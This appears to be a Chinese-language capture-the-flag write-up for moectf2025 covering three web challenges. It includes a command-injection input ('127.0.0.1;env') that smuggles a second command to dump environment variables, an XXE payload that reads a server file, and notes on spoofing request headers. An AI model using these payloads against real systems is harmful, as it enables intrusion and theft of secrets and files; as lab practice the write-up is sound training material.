---
title: "moectf2025-WP"
tags:
  - ctf
  - moectf
---

# 04 第四章 金曦破禁与七绝傀儡阵

put方法的发送：

```javascript
fetch("/void_rebirth",{
    "method":"PUT",
    "body":"新生！"
})
    .then(r=>r.text())
    .then(data=>console.log(data))
```

同时也可以使用`curl`发送：

```bash
curl -X PUT "http://docker.qingcen.net:30523/void_rebirth" -d "新生！"
```

http请求头：

`Host`  用于指定客户端访问的域名或IP 去哪？
`Referer` 包括当前请求页面的来源页面的地址 来自哪？
`X-Forwarded-For` 用来表示 HTTP 请求端真实 IP

## 09 第九章 星墟禁制·天机问路

在环境变量里面

```text
127.0.0.1;env
```

## 10 第十章 天机符阵

xxe，于是尝试注入脚本

在一次报错后发现有三个提前给好的标签，即**回显位**

 将**根元素名**改为`解析`,然后对于解析进行注入

```xml
<!DOCTYPE 解析 [
	<!ENTITY xxe SYSTEM "file:///var/www/html/flag.txt">
]>
<解析>&xxe;</解析>
```

这里比较阴险,放在了网站的根目录下面
